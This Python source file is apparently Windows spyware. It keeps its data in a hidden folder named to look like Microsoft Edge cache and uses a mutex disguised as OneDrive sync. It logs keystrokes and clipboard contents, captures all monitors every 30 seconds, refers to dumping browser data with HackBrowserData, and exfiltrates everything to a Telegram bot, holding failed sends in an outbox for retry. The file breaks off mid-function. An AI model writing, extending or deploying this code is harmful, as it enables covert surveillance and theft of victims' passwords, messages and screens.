import json
import os
import time
import shutil
import lzma
import pyperclip
from datetime import datetime, timedelta
from pynput.keyboard import Listener
import mss
import requests
from threading import Thread, Lock, RLock
import re
import sys
import subprocess
import tempfile
import html
import hmac
import ctypes

# Telegram Monitoring configuration
try:
    from config import BOT_TOKEN, CHAT_ID, SECRET_KEY
except ImportError:
    BOT_TOKEN = "YOUR_BOT_TOKEN"
    CHAT_ID = "YOUR_CHAT_ID"
    SECRET_KEY = "YOUR_SECRET_KEY"

# Intervals in seconds
SCREENSHOT_INTERVAL = 30
KEYLOG_SEND_INTERVAL = 120
OUTBOX_RETRY_INTERVAL = 60

# Windows process creation flag: run without spawning a console window
CREATE_NO_WINDOW = 0x08000000

STORAGE = os.path.join(os.getenv('LOCALAPPDATA'), 'Microsoft', 'EdgeCache')
SCREENSHOT_DIR = os.path.join(STORAGE, 'screenshots')
OUTBOX_DIR = os.path.join(STORAGE, 'outbox')
STATE_PATH = os.path.join(STORAGE, 'state.json')
DEBUG_LOG = os.path.join(STORAGE, 'debug.log')

last_clipboard = ""
state_lock = RLock()
session_start_time = datetime.now()
IS_PAUSED = False

# Simple brute-force protection for /auth (limits wrong secret-key attempts)
_auth_attempt_lock = Lock()
_auth_failed_attempts = 0
MAX_AUTH_ATTEMPTS = 10

# Serialises access to outbox/keylog_pending.txt: producers append failed chunks from
# several threads while retry_outbox() reads and rewrites the same file.
outbox_pending_lock = Lock()

# In-RAM cache for state.json so the poll loop does not read/parse the file every cycle.
# Invalidated automatically when the file mtime changes (e.g. a second instance wrote it).
_state_cache = None
_state_cache_mtime = None

# Storage housekeeping limits (keeps the hidden EdgeCache folder from growing forever)
MAX_SCREENSHOTS_BYTES = 500 * 1024 * 1024
MAX_SCREENSHOTS_AGE = 2 * 24 * 3600
MAX_OUTBOX_BYTES = 200 * 1024 * 1024
MAX_OUTBOX_AGE = 7 * 24 * 3600
MAX_KEYLOG_BUFFER_BYTES = 20 * 1024 * 1024
KEYLOG_BUFFER_KEEP_BYTES = 5 * 1024 * 1024
MAX_DEBUG_LOG_BYTES = 5 * 1024 * 1024
DEBUG_LOG_KEEP_BYTES = 1 * 1024 * 1024

# Single-instance mutex name + handle (kept alive for the whole process lifetime)
MUTEX_NAME = "Global\\OneDriveSync_EdgeCache_Mutex"
_mutex_handle = None

if not os.path.exists(STORAGE):
    try:
        os.makedirs(STORAGE, exist_ok=True)
        os.system(f'attrib +h "{STORAGE}"')
    except Exception as e:
        pass

os.makedirs(SCREENSHOT_DIR, exist_ok=True)
os.makedirs(OUTBOX_DIR, exist_ok=True)

def log_message(message):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    try:
        with open(DEBUG_LOG, "a", encoding="utf-8") as f:
            f.write(f"[{timestamp}] {message}\n")
    except Exception:
        pass

_win32_prototypes_ready = False

def configure_win32_prototypes():
    """Declare argtypes/restype for every Win32 call that returns or takes a handle.

    Without an explicit restype ctypes assumes c_int (32-bit) and silently
    truncates HWND/HDC/HBITMAP/HANDLE values, so window titles come back empty
    and webcam capture fails on x64. Idempotent; safe to call from any thread.
    """
    global _win32_prototypes_ready
    if _win32_prototypes_ready:
        return
    try:
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        gdi32 = ctypes.windll.gdi32

        # user32
        user32.GetForegroundWindow.restype = wintypes.HWND
        user32.GetDesktopWindow.restype = wintypes.HWND
        user32.GetWindowTextLengthW.argtypes = [wintypes.HWND]
        user32.GetWindowTextLengthW.restype = ctypes.c_int
        user32.GetWindowTextW.argtypes = [wintypes.HWND, wintypes.LPWSTR, ctypes.c_int]
        user32.GetWindowTextW.restype = ctypes.c_int
        user32.GetWindowThreadProcessId.argtypes = [wintypes.HWND, ctypes.POINTER(wintypes.DWORD)]
        user32.GetWindowThreadProcessId.restype = wintypes.DWORD
        user32.GetWindowRect.argtypes = [wintypes.HWND, ctypes.POINTER(wintypes.RECT)]
        user32.GetWindowRect.restype = wintypes.BOOL
        user32.GetWindowLongW.argtypes = [wintypes.HWND, ctypes.c_int]
        user32.GetWindowLongW.restype = ctypes.c_long
        user32.GetMonitorInfoW.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
        user32.GetMonitorInfoW.restype = wintypes.BOOL
        user32.GetDC.argtypes = [wintypes.HWND]
        user32.GetDC.restype = wintypes.HDC
        user32.ReleaseDC.argtypes = [wintypes.HWND, wintypes.HDC]
        user32.ReleaseDC.restype = ctypes.c_int
        user32.SendMessageW.argtypes = [wintypes.HWND, wintypes.UINT, wintypes.WPARAM, ctypes.c_void_p]
        user32.SendMessageW.restype = wintypes.LPARAM
        user32.DestroyWindow.argtypes = [wintypes.HWND]
        user32.DestroyWindow.restype = wintypes.BOOL

        # kernel32
        kernel32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
        kernel32.OpenProcess.restype = wintypes.HANDLE
        kernel32.QueryFullProcessImageNameW.argtypes = [
            wintypes.HANDLE, wintypes.DWORD, wintypes.LPWSTR, ctypes.POINTER(wintypes.DWORD)]
        kernel32.QueryFullProcessImageNameW.restype = wintypes.BOOL
        kernel32.CloseHandle.argtypes = [wintypes.HANDLE]
        kernel32.CloseHandle.restype = wintypes.BOOL

        # gdi32
        gdi32.CreateCompatibleDC.argtypes = [wintypes.HDC]
        gdi32.CreateCompatibleDC.restype = wintypes.HDC
        gdi32.CreateCompatibleBitmap.argtypes = [wintypes.HDC, ctypes.c_int, ctypes.c_int]
        gdi32.CreateCompatibleBitmap.restype = wintypes.HBITMAP
        gdi32.SelectObject.argtypes = [wintypes.HDC, wintypes.HGDIOBJ]
        gdi32.SelectObject.restype = wintypes.HGDIOBJ
        gdi32.CreateDCW.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.LPCWSTR, ctypes.c_void_p]
        gdi32.CreateDCW.restype = wintypes.HDC
        gdi32.DeleteDC.argtypes = [wintypes.HDC]
        gdi32.DeleteDC.restype = wintypes.BOOL
        gdi32.DeleteObject.argtypes = [wintypes.HGDIOBJ]
        gdi32.DeleteObject.restype = wintypes.BOOL
        gdi32.BitBlt.argtypes = [
            wintypes.HDC, ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.c_int,
            wintypes.HDC, ctypes.c_int, ctypes.c_int, wintypes.DWORD]
        gdi32.BitBlt.restype = wintypes.BOOL

        # gdiplus (used only when saving the captured bitmap as PNG)
        try:
            gdiplus = ctypes.windll.gdiplus
            gdiplus.GdiplusStartup.argtypes = [
                ctypes.POINTER(ctypes.c_ulonglong), ctypes.c_void_p, ctypes.c_void_p]
            gdiplus.GdiplusStartup.restype = ctypes.c_int
            gdiplus.GdiplusShutdown.argtypes = [ctypes.c_ulonglong]
            gdiplus.GdiplusShutdown.restype = None
            gdiplus.GdipCreateBitmapFromHBITMAP.argtypes = [
                ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p)]
            gdiplus.GdipCreateBitmapFromHBITMAP.restype = ctypes.c_int
            gdiplus.GdipSaveImageToFile.argtypes = [
                ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_void_p, ctypes.c_void_p]
            gdiplus.GdipSaveImageToFile.restype = ctypes.c_int
            gdiplus.GdipDisposeImage.argtypes = [ctypes.c_void_p]
            gdiplus.GdipDisposeImage.restype = ctypes.c_int
        except Exception as e:
            log_message(f"Could not configure gdiplus prototypes: {e}")

        # avicap32 is optional; absent on some SKUs
        try:
            avicap32 = ctypes.windll.avicap32
            avicap32.capCreateCaptureWindowW.argtypes = [
                wintypes.LPCWSTR, wintypes.DWORD, ctypes.c_int, ctypes.c_int,
                ctypes.c_int, ctypes.c_int, wintypes.HWND, ctypes.c_int]
            avicap32.capCreateCaptureWindowW.restype = wintypes.HWND
        except Exception as e:
            log_message(f"Could not configure avicap32 prototypes: {e}")
    except Exception as e:
        log_message(f"Could not configure Win32 prototypes: {e}")
    _win32_prototypes_ready = True

def load_state():
    global _state_cache, _state_cache_mtime
    default_state = {
        "last_screenshot_sent": "1970-01-01 00:00:00",
        "last_keylog_sent": "1970-01-01 00:00:00",
        "last_outbox_retry": "1970-01-01 00:00:00",
        "telegram_offset": 0,
        "screenshot_interval": 60,
        "keylog_send_interval": 600,
        "outbox_retry_interval": 60,
        "machine_name": "",
        "paused": False,
        "chat_id": ""
    }
    with state_lock:
        if os.path.exists(STATE_PATH):
            try:
                current_mtime = os.path.getmtime(STATE_PATH)
                if _state_cache is not None and _state_cache_mtime == current_mtime:
                    # Return a shallow copy so callers can mutate without touching the cache
                    return dict(_state_cache)

                with open(STATE_PATH, "r", encoding="utf-8") as f:
                    state = json.load(f)
                    modified = False
                    for k in default_state:
                        if k not in state:
                            state[k] = default_state[k]
                            modified = True
                    if modified:
                        try:
                            with open(STATE_PATH, "w", encoding="utf-8") as wf:
                                json.dump(state, wf, indent=4)
                        except Exception:
                            pass
                    _state_cache = dict(state)
                    try:
                        _state_cache_mtime = os.path.getmtime(STATE_PATH)
                    except Exception:
                        _state_cache_mtime = None
                    return state
            except Exception as e:
                log_message(f"Error loading state: {e}")
        else:
            try:
                with open(STATE_PATH, "w", encoding="utf-8") as f:
                    json.dump(default_state, f, indent=4)
                _state_cache = dict(default_state)
                try:
                    _state_cache_mtime = os.path.getmtime(STATE_PATH)
                except Exception:
                    _state_cache_mtime = None
            except Exception as e:
                log_message(f"Error saving state: {e}")
    return dict(default_state)

def save_state(state):
    global _state_cache, _state_cache_mtime
    with state_lock:
        try:
            tmp_path = STATE_PATH + ".tmp"
            with open(tmp_path, "w", encoding="utf-8") as f:
                json.dump(state, f, indent=4)
            os.replace(tmp_path, STATE_PATH)
            _state_cache = dict(state)
            try:
                _state_cache_mtime = os.path.getmtime(STATE_PATH)
            except Exception:
                _state_cache_mtime = None
        except Exception as e:
            log_message(f"Error saving state: {e}")

def update_state(**kwargs):
    # Keep the whole read-modify-write cycle under a single lock to avoid lost updates
    with state_lock:
        state = load_state()
        for key, value in kwargs.items():
            if value is not None:
                state[key] = value
        save_state(state)

def process_keylog_text(raw_text):
    if not raw_text:
        return ""
    
    # Remove control characters like '\x01' (SOH), '\x04' (EOT) and other invisible control characters
    # except tab '\t' and newline '\n'
    cleaned = "".join(ch for ch in raw_text if ord(ch) >= 32 or ch in ['\n', '\r', '\t'])
    
    # Remove any literal string representation of control sequences (\x00 through \x1f)
    for code in range(32):
        if code not in (9, 10, 13):
            cleaned = cleaned.replace(chr(code), "")
            cleaned = cleaned.replace(f"\\x{code:02x}", "")
            cleaned = cleaned.replace(f"\\x{code:02X}", "")
    
    # Noise tokens to be removed (both bracketed and raw variants, case-insensitive).
    # IMPORTANT: only match bracketed forms [token] or whole words (\btoken\b) so that
    # real words containing the token as a substring (e.g. "weekend", "legend", "escape")
    # are NOT mangled.
    noises = [
        "esc", "caps_lock", "right_shift", "left_shift", "right_alt", "left_alt",
        "ctrlc", "ctrlv", "ctrlz", "alttab", "print_screen", "backspace",
        "left_windows", "end", "delete", "ctrl"
    ]
    for token in noises:
        t = re.escape(token)
        cleaned = re.sub(rf"\[{t}\]", "", cleaned, flags=re.IGNORECASE)
        cleaned = re.sub(rf"\b{t}\b", "", cleaned, flags=re.IGNORECASE)

    # Compress consecutive [⌫] tokens into [⌫N] (e.g. [⌫][⌫][⌫][⌫] -> [⌫4])
    def compress_bs(match):
        count = match.group(0).count("[⌫]")
        return f"[⌫{count}]" if count > 1 else "[⌫]"

    cleaned = re.sub(r'(?:\[⌫\])+', compress_bs, cleaned)

    # Replaces special bracketed tokens (case-insensitive patterns)
    specials = [
        (r"\[enter\]", "\n"),
        (r"\[space\]", " "),
        (r"\[tab\]", "[tab]"),
        (r"\[shift2\]", "@"),
        (r"\[shift4\]", "$")
    ]

    for pattern, replacement in specials:
        cleaned = re.sub(pattern, replacement, cleaned, flags=re.IGNORECASE)
        
    # Escape HTML special characters (like <, >, &) while keeping quotes unescaped
    cleaned = html.escape(cleaned, quote=False)
    return cleaned

def get_clipboard():
    try:
        content = pyperclip.paste().strip()
        return content if content else ""
    except Exception:
        return ""

def send_telegram_bundled(photo_paths, text):
    if not photo_paths and not text.strip():
        return True

    state = load_state()
    machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    prefix = f"[{machine}]"
    if text.strip() and prefix not in text:
        text = f"<b>[{machine}]</b> {text}"

    if not photo_paths:
        return send_telegram_message(text)

    # Determine if we should send text as caption or separate message
    use_caption = len(text) <= 1024
    caption_text = text if use_caption else ""

    success = False
    
    # 1. Send photo(s)
    if len(photo_paths) == 1:
        path = photo_paths[0]
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
        for i in range(3):
            try:
                with open(path, 'rb') as f:
                    data = {'chat_id': CHAT_ID, 'parse_mode': 'HTML'}
                    if caption_text.strip():
                        data['caption'] = caption_text
                    r = requests.post(url, data=data, files={'photo': f}, timeout=15)
                    if r.status_code == 200 and r.json().get('ok'):
                        success = True
                        break
                    elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                        data.pop('parse_mode', None)
                        f.seek(0)
                        r_retry = requests.post(url, data=data, files={'photo': f}, timeout=15)
                        if r_retry.status_code == 200 and r_retry.json().get('ok'):
                            success = True
                            break
            except Exception as e:
                log_message(f"sendPhoto failed for bundled send: {e}")
            time.sleep(1)
        
        if success:
            log_message(f"Successfully sent single photo: {os.path.basename(path)}")
            try:
                os.remove(path)
            except Exception:
                pass
        else:
            # Move to outbox
            try:
                dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
                if path != dest:
                    shutil.move(path, dest)
            except Exception:
                pass
    else:
        # Send as media group (album)
        chunks = [photo_paths[idx:idx+10] for idx in range(0, len(photo_paths), 10)]
        success = True
        
        for chunk_idx, chunk in enumerate(chunks):
            url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMediaGroup"
            chunk_success = False
            for attempt in range(3):
                files_handles = []
                try:
                    media = []
                    files = {}
                    for img_idx, path in enumerate(chunk):
                        name = f"photo_{img_idx}"
                        item = {'type': 'photo', 'media': f'attach://{name}', 'parse_mode': 'HTML'}
                        if chunk_idx == 0 and img_idx == 0 and caption_text.strip():
                            item['caption'] = caption_text
                        media.append(item)
                        
                        f = open(path, 'rb')
                        files_handles.append(f)
                        files[name] = f
                        
                    data = {
                        'chat_id': CHAT_ID,
                        'media': json.dumps(media)
                    }
                    r = requests.post(url, data=data, files=files, timeout=20)
                    if r.status_code == 200 and r.json().get('ok'):
                        chunk_success = True
                        break
                    elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                        for m in media:
                            m.pop('parse_mode', None)
                        data['media'] = json.dumps(media)
                        for f in files_handles:
                            f.seek(0)
                        r_retry = requests.post(url, data=data, files=files, timeout=20)
                        if r_retry.status_code == 200 and r_retry.json().get('ok'):
                            chunk_success = True
                            break
                except Exception as e:
                    log_message(f"sendMediaGroup failed: {e}")
                finally:
                    for h in files_handles:
                        try:
                            h.close()
                        except Exception:
                            pass
                time.sleep(1)
                
            if chunk_success:
                log_message(f"Successfully sent media group chunk {chunk_idx+1}")
                for path in chunk:
                    try:
                        os.remove(path)
                    except Exception:
                        pass
            else:
                success = False
                for path in chunk:
                    try:
                        dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
                        if path != dest:
                            shutil.move(path, dest)
                    except Exception:
                        pass

    # 2. If we chose not to use caption (because it was too long), send the text as separate message
    if not use_caption and text.strip():
        text_success = send_telegram_message(text)
        success = success and text_success
    elif not success and caption_text.strip():
        # The photo upload failed, so the caption - which carries the keylog text -
        # went down with it. Send it on its own instead of losing it silently.
        text_success = send_telegram_message(text)
        success = success and text_success

    return success

def send_telegram_document(path):
    if not os.path.exists(path):
        return False
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    success = False
    for i in range(3):
        try:
            with open(path, 'rb') as f:
                files = {'document': f}
                data = {'chat_id': CHAT_ID}
                r = requests.post(url, data=data, files=files, timeout=15)
                if r.status_code == 200 and r.json().get('ok'):
                    success = True
                    break
                else:
                    log_message(f"Telegram API error on document attempt {i+1}: {r.text}")
        except Exception as e:
            log_message(f"Attempt {i+1} sendDocument failed for {path}: {e}")
        time.sleep(1)
    
    if success:
        log_message(f"Successfully sent document: {os.path.basename(path)}")
        try:
            os.remove(path)
        except Exception as e:
            log_message(f"Error deleting sent document {path}: {e}")
        return True
    else:
        # Move to outbox on failure
        try:
            dest = os.path.join(OUTBOX_DIR, os.path.basename(path))
            if path != dest:
                shutil.move(path, dest)
                log_message(f"Moved document {os.path.basename(path)} to outbox after failing 3 times")
        except Exception as e:
            log_message(f"Failed to move document {path} to outbox: {e}")
        return False

def get_control_keyboard():
    return {
        "remove_keyboard": True
    }

def _split_html_chunks(text, chunk_size=3800):
    """Split text into <=chunk_size pieces, closing/reopening HTML tags so that
    each chunk is independently parseable by Telegram (no broken <pre>/<b>)."""
    tag_re = re.compile(r"</?([a-zA-Z][a-zA-Z0-9]*)[^>]*>")
    void_tags = {"br"}

    def open_tags(fragment):
        stack = []
        for m in tag_re.finditer(fragment):
            raw = m.group(0)
            name = m.group(1).lower()
            if raw.endswith("/>") or name in void_tags:
                continue
            if raw.startswith("</"):
                if name in stack:
                    idx = len(stack) - 1 - stack[::-1].index(name)
                    del stack[idx]
            else:
                stack.append(name)
        return stack

    chunks = []
    remaining = text
    while remaining:
        if len(remaining) <= chunk_size:
            chunks.append(remaining)
            break

        # Leave headroom for the closing tags we may have to append
        window = min(chunk_size, len(remaining) - 1)
        split_at = remaining.rfind("\n", 0, window)
        if split_at <= 0:
            split_at = window
        piece = remaining[:split_at]

        # close any tags still open at the end of this piece
        unclosed = open_tags(piece)
        closing = "".join(f"</{t}>" for t in reversed(unclosed))
        reopening = "".join(f"<{t}>" for t in unclosed)

        chunks.append(piece + closing)
        remaining = reopening + remaining[split_at:].lstrip("\n")

    return chunks

def setup_bot_commands():
    try:
        url = f"https://api.telegram.org/bot{BOT_TOKEN}/setMyCommands"
        commands = [
            {"command": "list", "description": "Liệt kê danh sách các máy đang hoạt động"},
            {"command": "status", "description": "Xem trạng thái và Bảng điều khiển các máy"},
            {"command": "help", "description": "Hướng dẫn sử dụng chi tiết"}
        ]
        requests.post(url, json={"commands": commands}, timeout=10)
    except Exception:
        pass

def send_telegram_message(text, save_on_fail=True, reply_markup=None, failed_chunks=None):
    if not text.strip():
        return True
    
    state = load_state()
    machine = state.get("machine_name") or os.environ.get('COMPUTERNAME', 'Unknown-PC')
    prefix = f"[{machine}]"
    if prefix not in text:
        text = f"<b>[{machine}]</b> {text}"
    
    # Split text into chunks that stay within Telegram's ~4096-character limit.
    # Tags are closed/reopened across chunk boundaries so HTML is never broken.
    chunks = _split_html_chunks(text)
    
    overall_success = True
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    
    for idx, chunk in enumerate(chunks):
        chunk_success = False
        for i in range(3):
            try:
                data = {'chat_id': CHAT_ID, 'text': chunk, 'parse_mode': 'HTML'}
                if reply_markup and idx == len(chunks) - 1:
                    data['reply_markup'] = json.dumps(reply_markup)
                r = requests.post(url, data=data, timeout=10)
                if r.status_code == 200 and r.json().get('ok'):
                    chunk_success = True
                    break
                elif r.status_code == 400 and "can't parse entities" in r.json().get('description', ''):
                    # Fallback to plain text if HTML parsing fails
                    data.pop('parse_mode', None)
                    r_retry = requests.post(url, data=data, timeout=10)
                    if r_retry.status_code == 200 and r_retry.json().get('ok'):
                        chunk_success = True
                        break
            except Exception:
                pass
            time.sleep(1)
            
        if not chunk_success:
            overall_success = False
            if failed_chunks is not None:
                failed_chunks.append(chunk)
            if save_on_fail:
                try:
                    pending_path = os.path.join(OUTBOX_DIR, "keylog_pending.txt")
                    with outbox_pending_lock:
                        with open(pending_path, "a", encoding="utf-8") as f:
                            f.write(chunk)
                    log_message("Appended failed keylog chunk to outbox/keylog_pending.txt")
                except Exception as e:
                    log_message(f"Failed to save pending keylog chunk: {e}")
                    
    return overall_success

def retry_outbox():
    if not os.path.exists(OUTBOX_DIR):
        return
    log_message("Scanning outbox for retries...")
    
    pending_path = os.path.join(OUTBOX_DIR, "keylog_pending.txt")
    if os.path.exists(pending_path) and os.path.getsize(pending_path) > 0:
        content = ""
        try:
            # Claim the file: read it and take it out of the outbox under the same lock
            # the producers use, so a chunk appended while we send is not overwritten.
            with outbox_pending_lock:
                with open(pending_path, "r", encoding="utf-8") as f:
                    content = f.read()
                try:
                    os.remove(pending_path)
                except Exception as e:
                    log_message(f"Error removing pending keylog file: {e}")
        except Exception as e:
            log_message(f"Error reading pending keylog file: {e}")
            content = ""

        if content.strip():
            failed_chunks = []
            if send_telegram_message(content, save_on_fail=False, failed_chunks=failed_chunks):
                log_message("Successfully sent pending keylogs from outbox")
            else:
                # Put ONLY the chunks that failed back, in front of anything appended
                # while we were sending; otherwise the chunks already delivered would be
                # sent again on the next retry.
                try:
                    with outbox_pending_lock:
                        leftover = ""
                        if os.path.exists(pending_path):
                            with open(pending_path, "r", encoding="utf-8") as f:
                                leftover = f.read()
                        with open(pending_path, "w", encoding="utf-8") as wf:
                            wf.write("".join(failed_chunks) + leftover)
                    log_message(
                        f"Failed to send {len(failed_chunks)} keylog chunk(s) from outbox; "
                        f"kept them for the next retry"
                    )
                except Exception as e:
                    log_message(f"Error rewriting pending keylog file: {e}")

    try:
        for file_name in os.listdir(OUTBOX_DIR):
            file_path = os.path.join(OUTBOX_DIR, file_name)
            if not os.path.isfile(file_path) or file_name == "keylog_pending.txt":
                continue
            
            sent = False
            if file_name.endswith('.png') or file_name.endswith('.bmp'):
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
                for i in range(3):
                    try:
                        with open(file_path, 'rb') as f:
                            r = requests.post(url, data={'chat_id': CHAT_ID}, files={'photo': f}, timeout=10)
                            if r.status_code == 200 and r.json().get('ok'):
                                sent = True
                                break
                    except Exception as e:
                        log_message(f"Retry sendPhoto for {file_name} failed: {e}")
                    time.sleep(1)
            else:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
                for i in range(3):
                    try:
                        with open(file_path, 'rb') as f:
                            r = requests.post(url, data={'chat_id': CHAT_ID}, files={'document': f}, timeout=15)
                            if r.status_code == 200 and r.json().get('ok'):
                                sent = True
                                break
                    except Exception as e:
                        log_message(f"Retry sendDocument for {file_name} failed: {e}")
                    time.sleep(1)
            
            if sent:
                log_message(f"Successfully sent queued file from outbox: {file_name}")
                try:
                    os.remove(file_path)
                except Exception as e:
                    log_message(f"Error removing {file_name} after retry success: {e}")
    except Exception as e:
        log_message(f"Error scanning outbox files: {e}")

def capture_all_screens():
    try:
        configure_win32_prototypes()
        from ctypes import wintypes
        user32 = ctypes.windll.user32
        gdi32 = ctypes.windll.gdi32

        try:
            ctypes.windll.shcore.SetProcessDpiAwareness(2)
        except Exception:
            try:
                user32.SetProcessDPIAware()
            except Exception:
                pass

        class MONITORINFOEXW(ctypes.Structure):
            _fields_ = [
                ('cbSize', wintypes.DWORD),
                ('rcMonitor', wintypes.RECT),
                ('rcWork', wintypes.RECT),
                ('dwFlags', wintypes.DWORD),
                ('szDevice', wintypes.WCHAR * 32)
            ]

        monitors = []
        def py_cb(hMonitor, hdcMonitor, lprcMonitor, dwData):
            mi = MONITORINFOEXW()
            mi.cbSize = ctypes.sizeof(MONITORINFOEXW)
            if user32.GetMonitorInfoW(hMonitor, ctypes.byref(mi)):
                left = mi.rcMonitor.left
                top = mi.rcMonitor.top
                width = mi.rcMonitor.right - mi.rcMonitor.left
                height = mi.rcMonitor.bottom - mi.rcMonitor.top
                monitors.append((mi.szDevice, left, top, width, height))
            return 1

        MONITORENUMPROC = ctypes.WINFUNCTYPE(ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p, ctypes.POINTER(wintypes.RECT), ctypes.c_void_p)
        user32.EnumDisplayMonitors(None, None, MONITORENUMPROC(py_cb), 0)

        if not monitors:
            return None

        min_left = min(m[1] for m in monitors)
        min_top = min(m[2] for m in monitors)
        max_right = max(m[1] + m[3] for m in monitors)
        max_bottom = max(m[2] + m[4] for m in monitors)
        total_width = max_right - min_left
        total_height = max_bottom - min_top

        hdc_screen = user32.GetDC(0)
        hdc_mem = gdi32.CreateCompatibleDC(hdc_screen)
        hbm = gdi32.CreateCompatibleBitmap(hdc_screen, total_width, total_height)
        hold = gdi32.SelectObject(hdc_mem, hbm)

        SRCCOPY = 0x00CC0020

        for dev, left, top, width, height in monitors:
            dest_x = left - min_left
            dest_y = top - min_top
            hdc_mon = gdi32.CreateDCW(dev, None, None, None)
            if hdc_mon:
                gdi32.BitBlt(hdc_mem, dest_x, dest_y, width, height, hdc_mon, 0, 0, SRCCOPY)
                gdi32.DeleteDC(hdc_mon)

        gdi32.SelectObject(hdc_mem, hold)

        gdiplus = ctypes.windll.gdiplus

        class GdiplusStartupInput(ctypes.Structure):
            _fields_ = [
                ('GdiplusVersion', ctypes.c_uint32),
                ('DebugEventCallback', ctypes.c_void_p),
                ('SuppressBackgroundThread', ctypes.c_int32),
                ('SuppressExternalCodecs', ctypes.c_int32)
            ]

        class CLSID(ctypes.Structure):
            _fields_ = [
                ('Data1', ctypes.c_ulong),
                ('Data2', ctypes.c_ushort),
                ('Data3', ctypes.c_ushort),
                ('Data4', ctypes.c_byte * 8)
            ]

        token = ctypes.c_ulonglong()
        gdiplus_input = GdiplusStartupInput(1, None, 0, 0)
        gdiplus.GdiplusStartup(ctypes.byref(token), ctypes.byref(gdiplus_input), None)

        CLSID_PNG = CLSID(
            0x557cf406, 0x1a04, 0x11d3,
            (ctypes.c_byte * 8)(0x9a, 0x73, 0x00, 0x00, 0xf8, 0x1e, 0xf3, 0x2e)
        )

        pbitmap = ctypes.c_void_p()
        gdiplus.GdipCreateBitmapFromHBITMAP(hbm, 0, ctypes.byref(pbitmap))

        current_time = datetime.now().strftime("%Y%m%d_%H%M%S")
        screenshot_path = os.path.join(SCREENSHOT_DIR, f"screenshot_{current_time}.png")

        gdiplus.GdipSaveImageToFile(pbitmap, ctypes.c_wchar_p(screenshot_path), ctypes.byref(CLSID_PNG), None)
        gdiplus.GdipDisposeImage(pbitmap)
        gdiplus.GdiplusShutdown(token)

        gdi32.DeleteObject(hbm)
        gdi32.DeleteDC(hdc_mem)
        user32.ReleaseDC(0, hdc_screen)

        return screenshot_path
    except Exception as e:
        log_message(f"Error in capture_all_screens: {e}")
        return None

def screen_thread_func():
    log_message("Screen capture thread started")
    # Use the monotonic clock: a system-clock change (NTP sync, manual change, DST)
    # would otherwise stall captures for hours or fire them back-to-back.
    last_capture = time.monotonic() - SCREENSHOT_INTERVAL
    while True:
        try:
            if not IS_PAUSED:
                if time.monotonic() - last_capture >= SCREENSHOT_INTERVAL:
                    screenshot_path = capture_all_screens()
                    if not screenshot_path:
                        current_time = datetime.now().strftime("%Y%m%d_%H%M%S")
                        screenshot_path = os.path.join(SCREENSHOT_DIR, f"screenshot_{current_time}.png")
                        with mss.mss() as sct:
                            sct.shot(output=screenshot_path)
                    last_capture = time.monotonic()
                    log_message(f"Captured screenshot: {os.path.basename(screenshot_path)}")
        except Exception as e:
            log_message(f"Error in ScreenThread: {e}")
        time.sleep(5)  # Small sleeping period for lightweight polling

def clear_folder():
    try:
        # Clear screenshots
        for file in os.listdir(SCREENSHOT_DIR):
            try:
                os.remove(os.path.join(SCREENSHOT_DIR, file))
            except Exception:
                pass
        # Clear outbox
        for file in os.listdir(OUTBOX_DIR):
            try:
                os.remove(os.path.join(OUTBOX_DIR, file))
            except Exception:
                pass
        # Clear leftover browser dump (HackBrowserData output)
        shutil.rmtree(BROWSER_DUMP_DIR, ignore_errors=True)
        # Clear keylog buffer
        buffer_path = os.path.join(STORAGE, "keylog_buffer.txt")
        if os.path.exists(buffer_path):
            try:
                with open(buffer_path, "w", encoding="utf-8"):
                    pass
            except Exception:
                pass
    except Exception as e:
        log_message(f"Error in clear_folder: {e}")

def _prune_dir(path, max_bytes, max_age_seconds, protect=()):
    """Delete files in `path` that are older than max_age, then oldest-first until
    total size is under max_bytes. `protect` is a set of filenames never removed.
    Returns (deleted_count, freed_bytes)."""
    deleted = 0
    freed = 0
    protect = set(protect)
    try:
        entries = []
        now = time.time()
        for name in os.listdir(path):
            if name in protect:
                continue
            fp = os.path.join(path, name)
            if not os.path.isfile(fp):
                continue
            try:
                st = os.stat(fp)
            except Exception:
                continue
            # Don't touch files that are currently being written (very recent <5s)
            if now - st.st_mtime < 5:
                continue
            entries.append((st.st_mtime, st.st_size, fp))

        # 1. age-based pruning
        keep = []
        for mtime, size, fp in entries:
            if now - mtime > max_age_seconds:
                try:
                    os.remove(fp)
                    deleted += 1
                    freed += size
                except Exception:
                    keep.append((mtime, size, fp))
            else:
                keep.append((mtime, size, fp))

        # 2. size-based pruning (oldest first)
        total = sum(size for _, size, _ in keep)
        if total > max_bytes:
            for mtime, size, fp in sorted(keep):
                if total <= max_bytes:
                    break
                try:
                    os.remove(fp)
                    deleted += 1
                    freed += size
                    total -= size
                except Exception:
                    pass
    except Exception as e:
        log_message(f"Error pruning {path}: {e}")
    return deleted, freed

def _trim_file_tail(path, max_bytes, keep_bytes):
    """If file larger than max_bytes, keep only the newest keep_bytes at the end."""
    try:
        if not os.path.exists(path) or os.path.getsize(path) <= max_bytes:
            return False
        with open(path, "rb") as f:
            f.seek(-keep_bytes, os.SEEK_END)
            tail = f.read()
        # Avoid cutting a multi-byte UTF-8 char in half: drop up to 3 leading bytes
        # until the first byte is not a continuation byte (0b10xxxxxx).
        for _ in range(4):
            if not tail or (tail[0] & 0xC0) != 0x80:
                break
            tail = tail[1:]
        with open(path, "wb") as f:
            f.write(tail)
        return True
    except Exception as e:
